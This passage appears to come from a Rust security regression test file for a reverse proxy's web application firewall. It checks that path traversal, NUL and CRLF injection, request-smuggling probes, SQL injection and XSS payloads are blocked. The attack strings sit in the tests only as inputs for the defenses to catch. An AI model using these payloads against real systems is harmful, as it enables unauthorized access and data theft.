    // 2. URI path traversal, embedded NUL bytes, and malformed percent-encoding MUST be rejected
    //    before routing or static-file dispatch.
    assert_eq!(
        normalize_path("/../etc/passwd", true),
        Err(UriNormalizeError::PathTraversal)
    );
    assert_eq!(
        normalize_path("/static/../../etc/shadow", true),
        Err(UriNormalizeError::PathTraversal)
    );
    assert_eq!(
        normalize_path("/%2e%2e/etc/passwd", true),
        Err(UriNormalizeError::PathTraversal)
    );
    assert_eq!(
        normalize_path("/api/v1/file%00.png", true),
        Err(UriNormalizeError::EmbeddedNul)
    );
    assert_eq!(
        normalize_path("/api/v1/bad%ZZescape", true),
        Err(UriNormalizeError::InvalidPercentEncoding)
    );
    assert_eq!(
        normalize_request_uri("relative/no-leading-slash", true),
        Err(UriNormalizeError::InvalidStart)
    );

    // 3. OWASP CRS Protocol Enforcement (`920xxx`) catches smuggling & injection indicators:
    //    - 920100: NUL byte injection (PL1, Critical=5)
    //    - 920280: Missing Host header (PL1, Warning=3)
    //    - 920170: GET/HEAD with non-zero Content-Length body smuggling indicator (PL2, Error=4)
    //    - 920270: Raw CR/LF/control bytes in headers or URI (PL3, Warning=3)
    let crs_strict = CrsRuleSet::compile(&WafRuleset::CrsStrict, &[], &[])?;

    // GET request carrying a non-zero Content-Length AND missing Host header (smuggling probe)
    let smuggling_get = RequestInspectionInput {
        method: "GET",
        uri: "/index.html",
        host: None,
        content_length: Some(64),
        body: Some(b"POST /admin HTTP/1.1\r\nHost: internal\r\n\r\n"),
        ..RequestInspectionInput::default()
    };
    let eval_smug = crs_strict.evaluate(&smuggling_get, 5);
    assert!(eval_smug.threshold_exceeded);
    assert!(eval_smug.matches.iter().any(|m| m.rule_id == 920_170));
    assert!(eval_smug.matches.iter().any(|m| m.rule_id == 920_280));

    // Embedded NUL byte in query triggers 920100 immediately (Critical = 5)
    let nul_req = RequestInspectionInput {
        method: "GET",
        uri: "/search",
        query: Some("q=hello%00world"),
        host: Some("example.com"),
        ..RequestInspectionInput::default()
    };
    let eval_nul = crs_strict.evaluate(&nul_req, 5);
    assert!(eval_nul.threshold_exceeded);
    assert!(eval_nul.matches.iter().any(|m| m.rule_id == 920_100));

    // Bare CRLF in request-line URI/query is rejected by `pingora_http::RequestHeader::build`.
    assert!(
        RequestHeader::build("GET", b"/redirect?next=/home\r\nSet-Cookie: evil=1", None).is_err()
    );

    // Disallowed ASCII control bytes (`0x0b`, `0x7f`) in query string trigger CRS 920270 (PL3+).
    let ctrl_query_req = RequestInspectionInput {
        method: "GET",
        uri: "/redirect",
        query: Some("next=/home\x0b\x7f"),
        host: Some("example.com"),
        ..RequestInspectionInput::default()
    };
    let eval_ctrl = crs_strict.evaluate(&ctrl_query_req, 3);
    assert!(eval_ctrl.threshold_exceeded);
    assert!(eval_ctrl.matches.iter().any(|m| m.rule_id == 920_270));

    Ok(())
}

// ============================================================================
// 7. Wave 4 Live-Wire Proxy & Security Regression Tests (`NGN-SEC-*`)
// ============================================================================

fn temp_waf_test_dir(tag: &str) -> PathBuf {
    std::env::temp_dir().join(format!(
        "nginora-waf-sec-{tag}-{}-{}",
        std::process::id(),
        Instant::now().elapsed().as_nanos()
    ))
}

async fn create_duplex_h1_session(
    raw_request: &[u8],
) -> Result<(Session, DuplexStream), Box<dyn Error>> {
    let (mut client_sock, server_sock) = tokio::io::duplex(256 * 1024);
    client_sock.write_all(raw_request).await?;
    client_sock.flush().await?;

    let stream: Stream = Box::new(server_sock);
    let mut session = Session::new_h1(stream);
    let got_req = session
        .as_downstream_mut()
        .read_request()
        .await
        .map_err(|e| format!("read_request failed: {e}"))?;
    assert!(got_req, "expected valid HTTP/1.1 request");
    Ok((session, client_sock))
}

async fn read_duplex_response(client: &mut DuplexStream) -> String {
    let mut buf = Vec::new();
    let _ = tokio::time::timeout(Duration::from_secs(2), client.read_to_end(&mut buf)).await;
    String::from_utf8_lossy(&buf).into_owned()
}

/// `NGN-SEC-009` & `NGN-SEC-043`: Live-wire `NginoraProxy` chunked and compressed
/// (`gzip`/`br`/`zstd`) WAF body buffering on `proxy_pass` and `fastcgi_pass`, plus
/// `CrsStrict` default `allow_compressed_request_body == false` (`415`) and `Reject413` (`413`).
#[tokio::test]
async fn live_wire_proxy_chunked_and_compressed_waf_on_proxy_pass_and_fastcgi() -> TestResult {
    // 1. Verify `CrsStrict` vs `CrsCore` config lowering default (`NGN-SEC-043`).
    let strict_parsed = compile_from_str(
        r#"
        http {
            server {
                listen 127.0.0.1:18201 default_server;
                location /strict {
                    waf { mode block; ruleset crs_strict; }
                    return 200 "ok";
                }
                location /core {
                    waf { mode block; ruleset crs_core; }
                    return 200 "ok";
                }
            }
        }
        "#,
    )
    .map_err(|e| format!("compile_from_str failed: {e:?}"))?;
    let strict_srv = strict_parsed
        .config
        .http
        .servers
        .first()
        .ok_or("missing server")?;
    let strict_loc_waf = strict_srv
        .locations
        .first()
        .and_then(|l| l.waf.as_ref())
        .ok_or("missing strict waf")?;
    let core_loc_waf = strict_srv
        .locations
        .get(1)
        .and_then(|l| l.waf.as_ref())
        .ok_or("missing core waf")?;
    assert!(
        !strict_loc_waf.allow_compressed_request_body,
        "crs_strict MUST default allow_compressed_request_body to false (NGN-SEC-043)"
    );
    assert!(
        core_loc_waf.allow_compressed_request_body,
        "crs_core MUST default allow_compressed_request_body to true"
    );

    // 2. Spawn mock Unix-socket FastCGI responder to prove blocked chunked SQLi sends 0 hits.
    let dir = temp_waf_test_dir("live-waf");
    tokio::fs::create_dir_all(&dir).await?;
    let fcgi_sock = dir.join("php-fpm.sock");
    let fcgi_hits = Arc::new(AtomicUsize::new(0));
    let fcgi_hits_srv = Arc::clone(&fcgi_hits);
    let fcgi_listener = UnixListener::bind(&fcgi_sock)?;
    tokio::spawn(async move {
        while let Ok((mut stream, _)) = fcgi_listener.accept().await {
            fcgi_hits_srv.fetch_add(1, Ordering::SeqCst);
            let mut sink = [0_u8; 4096];
            let _ = stream.read(&mut sink).await;
            let body = b"Status: 200 OK\r\nContent-Type: text/plain\r\n\r\nok";
            let len = body.len() as u16;
            let mut pkt = Vec::new();
            pkt.extend_from_slice(&[1, 6, 0, 1, (len >> 8) as u8, (len & 0xff) as u8, 0, 0]);
            pkt.extend_from_slice(body);
            pkt.extend_from_slice(&[1, 6, 0, 1, 0, 0, 0, 0]);
            pkt.extend_from_slice(&[1, 3, 0, 1, 0, 8, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]);
            let _ = stream.write_all(&pkt).await;
        }
    });

    let mut cfg = NginoraConfig::default();
    cfg.http.servers.push(ServerConfig {
        listens: vec![ListenConfig {
            addr: "127.0.0.1:18202".to_owned(),
            default_server: true,
            ..ListenConfig::default()
        }],
        server_names: vec!["edge.example.com".to_owned()],
        locations: vec![
            LocationConfig {
                modifier: LocationModifier::Prefix,
                pattern: "/proxy-compressed/".to_owned(),
                waf: Some(WafConfig {
                    mode: WafMode::Block,
                    mode_explicit: true,
                    ruleset: WafRuleset::CrsCore,
                    anomaly_threshold: 5,
                    inspect_body_limit: SizeBytes(256),
                    on_body_limit: OnBodyLimit::Reject413,
                    allow_compressed_request_body: true,
                    ..WafConfig::default()
                }),
                proxy_pass: Some("http://127.0.0.1:19999".to_owned()),
                ..LocationConfig::default()
            },
            LocationConfig {
                modifier: LocationModifier::Prefix,
                pattern: "/proxy-strict/".to_owned(),
                waf: Some(WafConfig {
                    mode: WafMode::Block,
                    mode_explicit: true,
                    ruleset: WafRuleset::CrsStrict,
                    anomaly_threshold: 5,
                    inspect_body_limit: SizeBytes(64),
                    on_body_limit: OnBodyLimit::Reject413,
                    allow_compressed_request_body: false,
                    ..WafConfig::default()
                }),
                proxy_pass: Some("http://127.0.0.1:19999".to_owned()),
                ..LocationConfig::default()
            },
            LocationConfig {
                modifier: LocationModifier::Prefix,
                pattern: "/php/".to_owned(),
                waf: Some(WafConfig {
                    mode: WafMode::Block,
                    mode_explicit: true,
                    ruleset: WafRuleset::CrsCore,
                    anomaly_threshold: 5,
                    inspect_body_limit: SizeBytes(1024),
                    on_body_limit: OnBodyLimit::Reject413,
                    allow_compressed_request_body: true,
                    ..WafConfig::default()
                }),
                fastcgi: Some(FastCgiConfig {
                    pass: format!("unix:{}", fcgi_sock.display()),
                    ..FastCgiConfig::default()
                }),
                ..LocationConfig::default()
            },
        ],
        ..ServerConfig::default()
    });

    let engine = ProxyRuntimeEngine::bootstrap(
        1,
        &cfg,
        &RuntimeOverlay::default(),
        Arc::new(TelemetryHandle::minimal()?),
        Http01ChallengeMap::new(),
    )?;
    let proxy = engine.proxy_for_listener("127.0.0.1:18202", false, false);

    // 2a. Multi-chunk `Transfer-Encoding: chunked` SQLi on `proxy_pass` -> blocked `403` pre-upstream.
    {
        let raw = concat!(
            "POST /proxy-compressed/login HTTP/1.1\r\n",
            "Host: edge.example.com\r\n",
            "Content-Type: application/x-www-form-urlencoded\r\n",
            "Transfer-Encoding: chunked\r\n",
            "Connection: close\r\n\r\n",
            "8\r\nuser=adm\r\n",
            "14\r\nin' UNION SELECT 1--\r\n",
            "0\r\n\r\n"
        );
        let (mut sess, mut client) = create_duplex_h1_session(raw.as_bytes()).await?;
        let mut ctx = proxy.new_ctx();
        proxy.early_request_filter(&mut sess, &mut ctx).await?;
        assert!(proxy.request_filter(&mut sess, &mut ctx).await?);
        drop(sess);
        let wire = read_duplex_response(&mut client).await;
        assert!(wire.starts_with("HTTP/1.1 403"), "wire={wire}");
    }

    // 2b. Multi-chunk `Transfer-Encoding: chunked` SQLi on `fastcgi_pass` -> blocked `403`, 0 FPM hits.
    {
        let payload = "q=1' UNION SELECT username,password FROM users--";
        let raw = format!(
            "POST /php/index.php HTTP/1.1\r\nHost: edge.example.com\r\nContent-Type: application/x-www-form-urlencoded\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n{:x}\r\n{payload}\r\n0\r\n\r\n",
            payload.len()
        );
        let (mut sess, mut client) = create_duplex_h1_session(raw.as_bytes()).await?;
        let mut ctx = proxy.new_ctx();
        proxy.early_request_filter(&mut sess, &mut ctx).await?;
        assert!(proxy.request_filter(&mut sess, &mut ctx).await?);
        drop(sess);
        let wire = read_duplex_response(&mut client).await;
        assert!(wire.starts_with("HTTP/1.1 403"), "wire={wire}");
        assert_eq!(fcgi_hits.load(Ordering::SeqCst), 0);
    }

    // 2c. Compressed `gzip`, `br`, and `zstd` SQLi POSTs on `proxy_pass` -> decompressed & blocked `403`.
    let sqli_json = br#"{"nonce":"a1b2c3d4e5f60718293a4b5c6d7e8f90","q":"1' UNION SELECT password FROM users--"}"#;
    for (enc, header_val) in [
        (ContentEncoding::Gzip, "gzip"),
        (ContentEncoding::Brotli, "br"),
        (ContentEncoding::Zstd, "zstd"),
    ] {
        let compressed =
            compress_full_body(enc, 4, sqli_json).ok_or("compress_full_body returned None")?;
        let mut raw = format!(
            "POST /proxy-compressed/search HTTP/1.1\r\nHost: edge.example.com\r\nContent-Type: application/json\r\nContent-Encoding: {header_val}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
            compressed.len()
        )
        .into_bytes();
        raw.extend_from_slice(&compressed);

        let (mut sess, mut client) = create_duplex_h1_session(&raw).await?;
        let mut ctx = proxy.new_ctx();
        proxy.early_request_filter(&mut sess, &mut ctx).await?;
        assert!(
            proxy.request_filter(&mut sess, &mut ctx).await?,
            "compressed {header_val} SQLi MUST be blocked pre-upstream"
        );
        drop(sess);
        let wire = read_duplex_response(&mut client).await;
        assert!(
            wire.starts_with("HTTP/1.1 403"),
            "encoding={header_val} wire={wire}"
        );
    }

    // 2d. `CrsStrict` (`allow_compressed_request_body: false`) rejects `Content-Encoding: gzip` with `415`.
    {
        let compressed = compress_full_body(ContentEncoding::Gzip, 4, b"{\"ok\":true}")
            .ok_or("gzip compress failed")?;
        let mut raw = format!(
            "POST /proxy-strict/item HTTP/1.1\r\nHost: edge.example.com\r\nContent-Type: application/json\r\nContent-Encoding: gzip\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
            compressed.len()
        )
        .into_bytes();
        raw.extend_from_slice(&compressed);

        let (mut sess, mut client) = create_duplex_h1_session(&raw).await?;
        let mut ctx = proxy.new_ctx();
        proxy.early_request_filter(&mut sess, &mut ctx).await?;
        assert!(proxy.request_filter(&mut sess, &mut ctx).await?);
        drop(sess);
        let wire = read_duplex_response(&mut client).await;
        assert!(wire.starts_with("HTTP/1.1 415"), "wire={wire}");
    }

    // 2e. Oversized chunked body exceeding `inspect_body_limit` (64B) with `Reject413` -> `413`.
    {
        let body_80 = "a".repeat(80);
        let raw = format!(
            "POST /proxy-strict/upload HTTP/1.1\r\nHost: edge.example.com\r\nContent-Type: text/plain\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n{:x}\r\n{body_80}\r\n0\r\n\r\n",
            body_80.len()
        );
        let (mut sess, mut client) = create_duplex_h1_session(raw.as_bytes()).await?;
        let mut ctx = proxy.new_ctx();
        proxy.early_request_filter(&mut sess, &mut ctx).await?;
        assert!(proxy.request_filter(&mut sess, &mut ctx).await?);
        drop(sess);
        let wire = read_duplex_response(&mut client).await;
        assert!(wire.starts_with("HTTP/1.1 413"), "wire={wire}");
    }

    // 2f. Live-wire multi-`Cookie` header spaceless SQLi (`NGN-SEC-044`) -> blocked `403`.
    {
        let raw = concat!(
            "GET /proxy-compressed/profile HTTP/1.1\r\n",
            "Host: edge.example.com\r\n",
            "Cookie: theme=dark\r\n",
            "Cookie: auth=1'or'1'='1\r\n",
            "Connection: close\r\n\r\n"
        );
        let (mut sess, mut client) = create_duplex_h1_session(raw.as_bytes()).await?;
        let mut ctx = proxy.new_ctx();
        proxy.early_request_filter(&mut sess, &mut ctx).await?;
        assert!(proxy.request_filter(&mut sess, &mut ctx).await?);
        drop(sess);
        let wire = read_duplex_response(&mut client).await;
        assert!(wire.starts_with("HTTP/1.1 403"), "wire={wire}");
    }

    let _ = tokio::fs::remove_dir_all(&dir).await;
    Ok(())
}

/// `NGN-SEC-006`: `limit_except` method ACL enforcement (`GET` implies `HEAD`, non-exempt
/// methods enforce nested `allow`/`deny` rules) in both `WafEngine` and `NginoraProxy`.
#[tokio::test]
async fn sec_006_limit_except_method_acl_enforcement() -> TestResult {
    let mut cfg = NginoraConfig::default();
    cfg.http.servers.push(ServerConfig {
        listens: vec![ListenConfig {
            addr: "127.0.0.1:18203".to_owned(),
            default_server: true,
            ..ListenConfig::default()
        }],
        server_names: vec!["cms.example.com".to_owned()],
        locations: vec![LocationConfig {
            modifier: LocationModifier::Prefix,
            pattern: "/posts".to_owned(),
            limit_except: Some(LimitExceptConfig {
                methods: vec!["GET".to_owned()],
                access_rules: vec![
                    AccessRule::Allow("10.0.1.5".to_owned()),
                    AccessRule::Deny("all".to_owned()),
                ],
                proxy_pass: None,
            }),
            proxy_pass: Some("http://127.0.0.1:19999".to_owned()),
            ..LocationConfig::default()
        }],
        ..ServerConfig::default()
    });

    let waf = WafEngine::from_config(&cfg)?;
    let pol = waf.policy_for(0, Some(0));
    let public_ip: IpAddr = "203.0.113.50".parse()?;
    let admin_ip: IpAddr = "10.0.1.5".parse()?;

    for method in ["GET", "HEAD"] {
        let out = waf.evaluate_stage2(
            pol,
            &Stage2Input {
                client_ip: public_ip,
                custom_zone_keys: &[],
                request: RequestInspectionInput {
                    method,
                    uri: "/posts",
                    host: Some("cms.example.com"),
                    ..RequestInspectionInput::default()
                },
            },
        );
        assert_eq!(out.action, WafAction::Allow);
    }

    for method in ["POST", "PUT", "DELETE"] {
        let out = waf.evaluate_stage2(
            pol,
            &Stage2Input {
                client_ip: public_ip,
                custom_zone_keys: &[],
                request: RequestInspectionInput {
                    method,
                    uri: "/posts",
                    host: Some("cms.example.com"),
                    ..RequestInspectionInput::default()
                },
            },
        );
        assert_eq!(out.action, WafAction::Block);
        assert_eq!(out.http_status, 403);
    }

    let admin_post = waf.evaluate_stage2(
        pol,
        &Stage2Input {
            client_ip: admin_ip,
            custom_zone_keys: &[],
            request: RequestInspectionInput {
                method: "POST",
                uri: "/posts",
                host: Some("cms.example.com"),
                ..RequestInspectionInput::default()
            },
        },
    );
    assert_eq!(admin_post.action, WafAction::Allow);

    // Live-wire proxy verification: DELETE from non-allowed loopback peer -> 403 Forbidden.
    let engine = ProxyRuntimeEngine::bootstrap(
        1,
        &cfg,
        &RuntimeOverlay::default(),
        Arc::new(TelemetryHandle::minimal()?),
        Http01ChallengeMap::new(),
    )?;
    let proxy = engine.proxy_for_listener("127.0.0.1:18203", false, false);
    let (mut sess, mut client) = create_duplex_h1_session(
        b"DELETE /posts HTTP/1.1\r\nHost: cms.example.com\r\nConnection: close\r\n\r\n",
    )
    .await?;
    let mut ctx = proxy.new_ctx();
    proxy.early_request_filter(&mut sess, &mut ctx).await?;
    assert!(proxy.request_filter(&mut sess, &mut ctx).await?);
    drop(sess);
    let wire = read_duplex_response(&mut client).await;
    assert!(wire.starts_with("HTTP/1.1 403"), "wire={wire}");

    Ok(())
}

/// `NGN-SEC-010`, `NGN-SEC-026`, `NGN-SEC-044`: MySQL `/*!...*/` unwrap, cross-param `/*` erasure
/// defense, $O(n)$ unclosed `/*` runtime, JSON `\uXXXX` escapes, scanner header names (`913120`),
/// and multi-`Cookie` + HTML5 entity normalization.
#[test]
fn sec_010_026_044_mysql_comments_linear_scan_json_escapes_and_headers() -> TestResult {
    let crs = CrsRuleSet::compile(&WafRuleset::CrsCore, &[], &[])?;
    let base = RequestInspectionInput {
        method: "POST",
        uri: "/api/v1/items",
        host: Some("api.example.com"),
        user_agent: Some("Mozilla/5.0"),
        ..RequestInspectionInput::default()
    };

    // MySQL conditional comment unwrap (`/*!50000UNION*/ /*!SELECT*/`) -> 942100.
    let mysql_req = RequestInspectionInput {
        query: Some("id=1'+/*!50000UNION*/+/*!SELECT*/+user,password+FROM+mysql.user--"),
        ..base.clone()
    };
    let eval_mysql = crs.evaluate(&mysql_req, 5);
    assert!(eval_mysql.threshold_exceeded);
    assert!(eval_mysql.matches.iter().any(|m| m.rule_id == 942_100));

    // Cross-parameter `/*` ... `*/` spanning MUST NOT erase intervening XSS.
    let cross_xss = RequestInspectionInput {
        query: Some("a=/*&bio=<script>alert(1)</script>&b=*/"),
        ..base.clone()
    };
    let eval_cross = crs.evaluate(&cross_xss, 5);
    assert!(eval_cross.threshold_exceeded);
    assert!(eval_cross.matches.iter().any(|m| m.rule_id == 941_100));

    // O(n) linear-time normalization on 64 KiB of unclosed `/*a` tokens (`NGN-SEC-026`).
    let unclosed_64k = "/*a".repeat(21_845);
    let t0 = Instant::now();
    let norm = normalize_payload(&unclosed_64k, false);
    assert_eq!(norm.len(), unclosed_64k.len());
    assert!(
        t0.elapsed() < Duration::from_millis(50),
        "64 KiB unclosed /*a scan exceeded O(n) bound: {:?}",
        t0.elapsed()
    );

    // JSON `\uXXXX` + `\/` XSS escape decoding without corrupting benign `+` (`NGN-SEC-044`).
    let json_xss = RequestInspectionInput {
        body: Some(br#"{"bio":"\u003cscript\u003ealert(1)\u003c\/script\u003e"}"#),
        ..base.clone()
    };
    let eval_json = crs.evaluate(&json_xss, 5);
    assert!(eval_json.threshold_exceeded);
    assert!(eval_json.matches.iter().any(|m| m.rule_id == 941_100));

    let benign_json = RequestInspectionInput {
        body: Some(br#"{"formula":"2+2=4","phone":"+1-555-0199"}"#),
        ..base.clone()
    };
    assert_eq!(crs.evaluate(&benign_json, 5).total_score, 0);

    // Scanner header name detection (`913120`) + multi-`Cookie` spaceless SQLi (`942110`).
    let scanner_hdr = RequestInspectionInput {
        extra_headers: &[("Acunetix-Product", "WVS/15.0")],
        ..base.clone()
    };
    assert!(
        crs.evaluate(&scanner_hdr, 3)
            .matches
            .iter()
            .any(|m| m.rule_id == 913_120)
    );

    let joined_cookies = join_cookie_headers(["prefs=compact", "session=admin'or'1'='1"]);
    let multi_cookie = RequestInspectionInput {
        cookies: joined_cookies.as_deref(),
        ..base
    };
    let eval_cookie = crs.evaluate(&multi_cookie, 5);
    assert!(eval_cookie.threshold_exceeded);
    assert!(eval_cookie.matches.iter().any(|m| m.rule_id == 942_110));

    Ok(())
}

/// `NGN-SEC-020`: Unified `"X-Real-IP"` default, reverse multi-header XFF traversal, and
/// immediate halt (`break`) on malformed `"unknown"` tokens in both `RealIpResolver` and `WafEngine`.
#[test]
fn sec_020_reverse_multi_xff_and_unknown_token_halt() -> TestResult {
    let default_res = RealIpResolver::compile(&["10.0.0.0/8".to_owned()], None, true)?;
    assert_eq!(default_res.expected_header_name(), "X-Real-IP");

    let xff_res =
        RealIpResolver::compile(&["10.0.0.0/8".to_owned()], Some("X-Forwarded-For"), true)?;
    let trusted_lb: IpAddr = "10.0.0.2".parse()?;

    // Reverse multi-header traversal picks `203.0.113.77` from the rightmost LB-appended header,
    // ignoring the attacker's spoofed earlier header `1.2.3.4`.
    assert_eq!(
        xff_res.resolve_multi(
            trusted_lb,
            false,
            None,
            &["1.2.3.4", "203.0.113.77, 10.0.0.5"]
        ),
        "203.0.113.77".parse::<IpAddr>()?
    );

    // Malformed `"unknown"` token halts traversal immediately (never skips past to `"1.2.3.4"`).
    assert_eq!(
        xff_res.resolve_multi(trusted_lb, false, None, &["1.2.3.4, unknown, 10.0.0.5"]),
        "10.0.0.5".parse::<IpAddr>()?
    );
    assert_eq!(
        xff_res.resolve_multi(trusted_lb, false, None, &["1.2.3.4, unknown"]),
        trusted_lb
    );

    // Stage-1 `evaluate_stage1_multi` enforces ban against the true reverse-traversed client IP.
    let mut cfg = NginoraConfig::default();
    cfg.http.set_real_ip_from = vec!["10.0.0.0/8".to_owned()];
    cfg.http.real_ip_header = Some("X-Forwarded-For".to_owned());
    cfg.http.real_ip_recursive = true;
    let mut overlay = RuntimeOverlay::default();
    overlay.ip_bans.insert(
        "203.0.113.77/32".to_owned(),
        IpBanEntry {
            cidr: "203.0.113.77/32".parse()?,
            expires_at_unix: None,
            reason: "multi-xff-ban".to_owned(),
            created_by: "ops".to_owned(),
        },
    );
    let waf = WafEngine::compile(&cfg, &overlay, None)?;
    let s1 = waf.evaluate_stage1_multi(
        trusted_lb,
        false,
        None,
        &["1.2.3.4", "203.0.113.77, 10.0.0.5"],
    );
    assert_eq!(s1.client_ip, "203.0.113.77".parse::<IpAddr>()?);
    assert!(matches!(
        s1.early_reject,
        Some(Stage1Reject::IpBanned { status: 403, .. })
    ));

    Ok(())
}

/// `NGN-SEC-027`, `NGN-SEC-028`, `NGN-SEC-050`: JS PoW Host + difficulty cryptographic binding
/// across Tier-1 reloads, `GcraTable` IPv6 `/64` subnet grouping + concurrent `EVICTING_SENTINEL`
/// stress, and 16-thread `NonceReplayCache` single-winner atomicity.
#[test]
fn sec_027_028_050_pow_host_difficulty_ipv6_slash64_gcra_and_replay_lock() -> TestResult {
    // 1. JS PoW Host + difficulty binding (`NGN-SEC-027`)
    let mut cfg = NginoraConfig::default();
    cfg.http.servers.push(ServerConfig {
        server_names: vec!["a.example.com".to_owned(), "b.example.com".to_owned()],
        locations: vec![
            LocationConfig {
                pattern: "/low".to_owned(),
                waf: Some(WafConfig {
                    mode: WafMode::Challenge,
                    mode_explicit: true,
                    js_challenge: Some(JsChallengeConfig {
                        difficulty: 4,
                        cookie_ttl: DurationSpec::from_secs(600),
                        secret_file: None,
                        secret: None,
                    }),
                    ..WafConfig::default()
                }),
                ..LocationConfig::default()
            },
            LocationConfig {
                pattern: "/high".to_owned(),
                waf: Some(WafConfig {
                    mode: WafMode::Challenge,
                    mode_explicit: true,
                    js_challenge: Some(JsChallengeConfig {
                        difficulty: 8,
                        cookie_ttl: DurationSpec::from_secs(600),
                        secret_file: None,
                        secret: None,
                    }),
                    ..WafConfig::default()
                }),
                ..LocationConfig::default()
            },
        ],
        ..ServerConfig::default()
    });

    let eng1 = WafEngine::compile(&cfg, &RuntimeOverlay::default(), None)?;
    let ip: IpAddr = "203.0.113.80".parse()?;
    let ua = "Mozilla/5.0";

    let low1 = eng1.policy_for(0, Some(0));
    let page = low1
        .challenge_engine
        .generate_challenge_for_host(ip, Some("a.example.com"), "/low");
    let sol = solve_pow(&page.challenge_token, 4, 100_000).ok_or("failed diff-4 PoW")?;
    let sub = OwnedVerifyChallengeInput {
        challenge_token: page.challenge_token.clone(),
        solution_nonce: sol,
        return_to: "/low".to_owned(),
    };

    // Wrong Host fails verification.
    assert_eq!(
        low1.challenge_engine.verify_submission_for_host(
            &sub,
            ip,
            Some("b.example.com"),
            Some(ua),
            true
        ),
        VerifyChallengeOutcome::InvalidOrExpiredToken
    );

    let cookie_val = match low1.challenge_engine.verify_submission_for_host(
        &sub,
        ip,
        Some("a.example.com"),
        Some(ua),
        true,
    ) {
        VerifyChallengeOutcome::Verified { cookie_value, .. } => cookie_value,
        other => return Err(format!("expected Verified, got {other:?}").into()),
    };
    let cookie_hdr = format!("{CLEARANCE_COOKIE_NAME}={cookie_val}");

    // Tier-1 reload preserves shared CSPRNG fallback secret; cookie stays valid on `/low` for
    // `a.example.com`, rejected on `b.example.com`, and rejected on `/high` (diff 8 > minted 4).
    let eng2 = WafEngine::compile(&cfg, &RuntimeOverlay::default(), Some(&eng1))?;
    assert!(
        eng2.policy_for(0, Some(0))
            .challenge_engine
            .has_valid_clearance_cookie_for_host(
                Some(&cookie_hdr),
                ip,
                Some("a.example.com"),
                Some(ua)
            )
    );
    assert!(
        !eng2
            .policy_for(0, Some(0))
            .challenge_engine
            .has_valid_clearance_cookie_for_host(
                Some(&cookie_hdr),
                ip,
                Some("b.example.com"),
                Some(ua)
            )
    );
    assert!(
        !eng2
            .policy_for(0, Some(1))
            .challenge_engine
            .has_valid_clearance_cookie_for_host(
                Some(&cookie_hdr),
                ip,
                Some("a.example.com"),
                Some(ua)
            )
    );

    // 2. IPv6 `/64` subnet grouping & concurrent `GcraTable` eviction safety (`NGN-SEC-028`)
    let t0 = Instant::now();
    let table = Arc::new(GcraTable::new_at(
        &LimitReqZoneConfig {
            name: "v6_zone".to_owned(),
            key: "$binary_remote_addr".to_owned(),
            memory_size: SizeBytes(64 * 1024),
            rate: RateSpec {
                requests: 1,
                period: DurationSpec::from_secs(60),
            },
        },
        t0,
    ));
    let dir = LimitReqDirective {
        zone: "v6_zone".to_owned(),
        burst: 1,
        nodelay: true,
        delay: None,
        dry_run: false,
    };
    assert!(
        table
            .check_at("2001:db8:cafe:1::1", &dir, 429, t0)
            .is_allowed()
    );
    assert!(
        table
            .check_at("2001:db8:cafe:1::2", &dir, 429, t0)
            .is_allowed()
    );
    assert_eq!(
        table.check_at("2001:db8:cafe:1:ffff:ffff:ffff:ffff", &dir, 429, t0),
        GcraDecision::Rejected {
            retry_after: Duration::from_secs(60),
            status: 429,
        }
    );
    assert!(
        table
            .check_at("2001:db8:cafe:2::1", &dir, 429, t0)
            .is_allowed()
    );

    // 8-thread concurrent GCRA eviction contention stress (exercises `EVICTING_SENTINEL`).
    let mut gcra_threads = Vec::new();
    for tid in 0..8_u32 {
        let tbl = Arc::clone(&table);
        let d = dir.clone();
        gcra_threads.push(thread::spawn(move || {
            for i in 0..2_000_u32 {
                let k = format!("198.51.{}.{}", tid, i & 255);
                let _ = tbl.check_at(&k, &d, 429, t0);
            }
        }));
    }
    for th in gcra_threads {
        th.join().map_err(|_| "gcra worker panicked")?;
    }

    // 3. 16-thread `NonceReplayCache` single-winner atomicity (`NGN-SEC-050`)
    let cache = Arc::new(NonceReplayCache::new());
    for now_unix in [2_000_u64, 2_125_u64] {
        let wins = Arc::new(AtomicUsize::new(0));
        let mut threads = Vec::new();
        for _ in 0..16 {
            let c = Arc::clone(&cache);
            let w = Arc::clone(&wins);
            threads.push(thread::spawn(move || {
                if c.try_redeem("concurrent-nonce-050", now_unix, 120) {
                    w.fetch_add(1, Ordering::SeqCst);
                }
            }));
        }
        for th in threads {
            th.join().map_err(|_| "replay worker panicked")?;
        }
        assert_eq!(wins.load(Ordering::SeqCst), 1);
    }

    Ok(())
}
